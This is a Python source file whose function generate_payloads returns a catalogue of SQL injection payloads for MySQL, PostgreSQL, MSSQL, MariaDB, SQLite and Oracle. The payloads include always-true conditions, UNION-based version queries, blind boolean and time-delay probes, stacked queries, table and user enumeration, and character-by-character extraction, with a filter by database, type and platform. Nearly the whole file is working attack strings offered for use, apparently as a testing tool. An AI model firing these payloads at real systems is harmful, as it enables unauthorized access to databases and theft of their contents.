def generate_payloads(db_type="mysql", filters=None):
    all_payloads = [
        # ---------------- MYSQL ----------------
        {
            "type": "Error-Based Injection",
            "payload": "' OR 1=1 -- ",
            "description": "Alters logical condition to return all rows.",
            "database": "mysql",
            "platform": "web"
        },
        {
            "type": "Union-Based Injection",
            "payload": "' UNION SELECT NULL, version() -- ",
            "description": "Retrieves database version information.",
            "database": "mysql",
            "platform": "web"
        },
        {
            "type": "Boolean-Based Blind Injection",
            "payload": "' AND 1=1 -- ",
            "description": "Tests true condition behavior in responses.",
            "database": "mysql",
            "platform": "web"
        },
        {
            "type": "Time-Based Blind Injection",
            "payload": "' AND SLEEP(5) -- ",
            "description": "Introduces measurable response delay.",
            "database": "mysql",
            "platform": "linux"
        },
        {
            "type": "Comment Bypass Injection",
            "payload": "'/**/OR/**/1=1#",
            "description": "Uses inline comments to bypass filtering mechanisms.",
            "database": "mysql",
            "platform": "web"
        },

        # ---------------- POSTGRESQL ----------------
        {
            "type": "Error-Based Injection",
            "payload": "' OR 1=1 -- ",
            "description": "Forces condition to evaluate as true.",
            "database": "postgresql",
            "platform": "web"
        },
        {
            "type": "Union-Based Injection",
            "payload": "' UNION SELECT NULL, version() -- ",
            "description": "Extracts PostgreSQL version details.",
            "database": "postgresql",
            "platform": "web"
        },
        {
            "type": "Boolean-Based Blind Injection",
            "payload": "' AND 2>1 -- ",
            "description": "Checks conditional response behavior.",
            "database": "postgresql",
            "platform": "web"
        },
        {
            "type": "Time-Based Blind Injection",
            "payload": "' AND pg_sleep(5) -- ",
            "description": "Introduces delay for inference testing.",
            "database": "postgresql",
            "platform": "linux"
        },
        {
            "type": "Stacked Query Injection",
            "payload": "'; SELECT current_user; -- ",
            "description": "Attempts execution of additional statement.",
            "database": "postgresql",
            "platform": "linux"
        },

        # ---------------- MSSQL ----------------
        {
            "type": "Error-Based Injection",
            "payload": "' OR 1=1 -- ",
            "description": "Modifies WHERE clause logic.",
            "database": "mssql",
            "platform": "windows"
        },
        {
            "type": "Union-Based Injection",
            "payload": "' UNION SELECT NULL, @@version -- ",
            "description": "Retrieves SQL Server version.",
            "database": "mssql",
            "platform": "windows"
        },
        {
            "type": "Boolean-Based Blind Injection",
            "payload": "' AND 1=1 -- ",
            "description": "Evaluates true condition.",
            "database": "mssql",
            "platform": "windows"
        },
        {
            "type": "Time-Based Blind Injection",
            "payload": "' WAITFOR DELAY '0:0:5' -- ",
            "description": "Delays execution to observe timing behavior.",
            "database": "mssql",
            "platform": "windows"
        },
        {
            "type": "Stacked Query Injection",
            "payload": "'; SELECT SYSTEM_USER; -- ",
            "description": "Attempts to retrieve system-level user information.",
            "database": "mssql",
            "platform": "windows"
        },

        # ---------------- MARIADB ----------------
        {
            "type": "Error-Based Injection",
            "payload": "' OR 1=1 #",
            "description": "Uses hash-based comment style.",
            "database": "mariadb",
            "platform": "web"
        },
        {
            "type": "Union-Based Injection",
            "payload": "' UNION SELECT NULL, database() #",
            "description": "Retrieves current database name.",
            "database": "mariadb",
            "platform": "web"
        },
        {
            "type": "Boolean-Based Blind Injection",
            "payload": "' AND 5=5 #",
            "description": "Tests logical evaluation in query.",
            "database": "mariadb",
            "platform": "web"
        },
        {
            "type": "Time-Based Blind Injection",
            "payload": "' AND SLEEP(5) #",
            "description": "Introduces measurable response delay.",
            "database": "mariadb",
            "platform": "linux"
        },
        {
            "type": "Information Schema Enumeration",
            "payload": "' UNION SELECT table_name, NULL FROM information_schema.tables #",
            "description": "Attempts to enumerate table names.",
            "database": "mariadb",
            "platform": "web"
        },

        # ---------------- SQLITE3 ----------------
        {
            "type": "Error-Based Injection",
            "payload": "' OR 1=1 -- ",
            "description": "Alters conditional evaluation.",
            "database": "sqlite3",
            "platform": "web"
        },
        {
            "type": "Union-Based Injection",
            "payload": "' UNION SELECT sqlite_version(), NULL -- ",
            "description": "Retrieves SQLite version.",
            "database": "sqlite3",
            "platform": "web"
        },
        {
            "type": "Boolean-Based Blind Injection",
            "payload": "' AND 3=3 -- ",
            "description": "Checks true evaluation logic.",
            "database": "sqlite3",
            "platform": "web"
        },
        {
            "type": "Table Enumeration",
            "payload": "' UNION SELECT name, NULL FROM sqlite_master -- ",
            "description": "Attempts to enumerate database tables.",
            "database": "sqlite3",
            "platform": "web"
        },
        {
            "type": "Conditional Extraction",
            "payload": "' AND substr((SELECT name FROM sqlite_master LIMIT 1),1,1)='a' -- ",
            "description": "Tests character-based extraction logic.",
            "database": "sqlite3",
            "platform": "web"
        },

        # ---------------- ORACLE ----------------
        {
            "type": "Error-Based Injection",
            "payload": "' OR 1=1 -- ",
            "description": "Modifies query logic to evaluate true.",
            "database": "oracle",
            "platform": "linux"
        },
        {
            "type": "Union-Based Injection",
            "payload": "' UNION SELECT banner, NULL FROM v$version -- ",
            "description": "Retrieves Oracle version information.",
            "database": "oracle",
            "platform": "linux"
        },
        {
            "type": "Boolean-Based Blind Injection",
            "payload": "' AND 1=1 -- ",
            "description": "Evaluates logical condition in Oracle.",
            "database": "oracle",
            "platform": "linux"
        },
        {
            "type": "Time-Based Blind Injection",
            "payload": "' AND DBMS_LOCK.SLEEP(5) -- ",
            "description": "Introduces delay for timing inference.",
            "database": "oracle",
            "platform": "linux"
        },
        {
            "type": "User Enumeration",
            "payload": "' UNION SELECT username, NULL FROM all_users -- ",
            "description": "Attempts to retrieve database user list.",
            "database": "oracle",
            "platform": "linux"
        }
    ]
    # Step 1: filter by database if db_type is given
    if db_type: all_payloads = [p for p in all_payloads if p.get('database') == db_type]

    # Step 2: apply generic filters
    if filters:
        filtered = []
        for p in all_payloads:
            match = True
            if 'type' in filters and filters['type'].lower() not in p['type'].lower(): match = False
            if 'platform' in filters and p.get('platform') != filters['platform']: match = False
            if match: filtered.append(p)
        return filtered
    return all_payloads
